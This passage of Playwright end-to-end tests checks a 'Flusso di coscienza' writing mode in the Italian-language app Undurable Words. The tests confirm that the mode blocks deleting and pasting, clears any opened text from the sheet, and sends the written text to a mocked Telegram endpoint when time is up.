  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await expect(page.locator('#about-title')).toBeInViewport();
  await expect(archive.getByText('Flusso di coscienza: per attivarlo')).toHaveCount(0);
  await page.getByRole('button', { name: 'Torna al foglio' }).click();

  await write(page, 'Si cancella.');
  await page.keyboard.press('Backspace');
  await expect(page$(page)).toHaveValue('Si cancella');
});

test('M5: "Flusso di coscienza" refuses deleting, has no TimeUp and sends the text at time-up', async ({ page }) => {
  const docs: string[] = [];
  await page.route('https://api.telegram.org/**', async (route) => {
    if (route.request().url().endsWith('/sendDocument')) docs.push(route.request().postDataBuffer()?.toString('utf8') ?? '');
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.clock.install();
  await page.goto('/');
  await linkTelegram(page);

  const toggle = page.getByRole('button', { name: /^Flusso di coscienza/ });
  await tools(page);
  await toggle.click();
  await expect(toggle).toHaveAttribute('aria-pressed', 'true');
  // "Flusso di coscienza" opens no file: like a paste, it would put text not typed.
  await expect(page.getByRole('button', { name: /^Apri un testo/ })).toHaveCount(0);
  await write(page, 'Avanti');
  await page.keyboard.press('Backspace');
  await page.keyboard.press('Control+Backspace');
  await expect(page$(page)).toHaveValue('Avanti');
  await expect(page.getByText('Flusso di coscienza: si va solo avanti.')).toBeVisible();
  await page.keyboard.press('Home');
  await page.evaluate(() => {
    const dt = new DataTransfer();
    dt.setData('text/plain', 'INCOLLATO');
    document.querySelector('textarea')!.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
  });
  await expect(page.locator('.toast.on')).toHaveText('Qui si scrive, non si incolla.');
  await page.keyboard.type(' sempre.');
  await toEdge(page);
  await expect(page.getByRole('button', { name: 'Copia' })).toHaveCount(0);
  await expect(page.getByRole('button', { name: 'Ho finito' })).toBeVisible();

  await page.clock.fastForward(601_000);
  await expect(page.getByText('Tempo. Puoi fermarti qui.')).toHaveCount(0);
  await expect(page.getByRole('heading', { name: 'A domani.' })).toBeVisible();
  await expect.poll(() => docs.length).toBe(1);
  expect(docs[0]).toContain('Avanti sempre.');
  await expect(page.getByText('Il testo è partito per Telegram.')).toBeVisible({ timeout: 10_000 });
  const { state } = (await readStore(page)) as { state: { settings: { getto?: boolean } } };
  expect(state.settings.getto).toBe(true);
});

async function openFile(page: Page, text: string) {
  await tools(page);
  const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.getByRole('button', { name: /^Apri un testo/ }).click()]);
  await chooser.setFiles({ name: 'vecchio.md', mimeType: 'text/markdown', buffer: Buffer.from(text) });
  await expect(page$(page)).toHaveValue(text);
}

test('M5: turning "Flusso di coscienza" on takes an opened text off the sheet, and off puts it back', async ({ page }) => {
  const docs: string[] = [];
  await page.route('https://api.telegram.org/**', async (route) => {
    if (route.request().url().endsWith('/sendDocument')) docs.push(route.request().postDataBuffer()?.toString('utf8') ?? '');
    await route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } });
  });
  await page.goto('/');
  await linkTelegram(page);
  await openFile(page, 'Testo importato.');

  const toggle = page.getByRole('button', { name: /^Flusso di coscienza/ });
  await tools(page);
  await toggle.click();
  await expect(page.locator('.toast.on')).toHaveText('Qui si parte dal foglio bianco.');
  await expect(page$(page)).toHaveValue('');
  await expect(page.locator('.view')).toHaveText('');

  await tools(page);
  await toggle.click();
  await expect(page$(page)).toHaveValue('Testo importato.');
  await expect(page.locator('.view')).toHaveText('Testo importato.');
  await expect(page.locator('.bar.on')).toHaveCount(0);

  await tools(page);
  await toggle.click();
  await write(page, 'Solo questo.');
  await expect(page$(page)).toHaveValue('Solo questo.');
  await finishWriting(page);
  await expect.poll(() => docs.length).toBe(1);
  expect(docs[0]).toContain('Solo questo.');
  expect(docs[0]).not.toContain('importato');
});

test('M5: linking a bot again with "Flusso di coscienza" still on also takes an opened text off the sheet', async ({ page }) => {
  await page.route('https://api.telegram.org/**', (route) =>
    route.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}', headers: { 'access-control-allow-origin': '*' } }),
  );
  await page.goto('/');
  await linkTelegram(page);
  await tools(page);
  await page.getByRole('button', { name: /^Flusso di coscienza/ }).click();
  await tools(page);
  await page.getByRole('button', { name: "Che cos'è Undurable Words" }).click();
  await page.getByRole('button', { name: 'Scollega' }).click();
  await page.getByRole('button', { name: 'Torna al foglio' }).click();
  await openFile(page, 'Testo importato.');
  await linkTelegram(page);
  await expect(page$(page)).toHaveValue('');
});
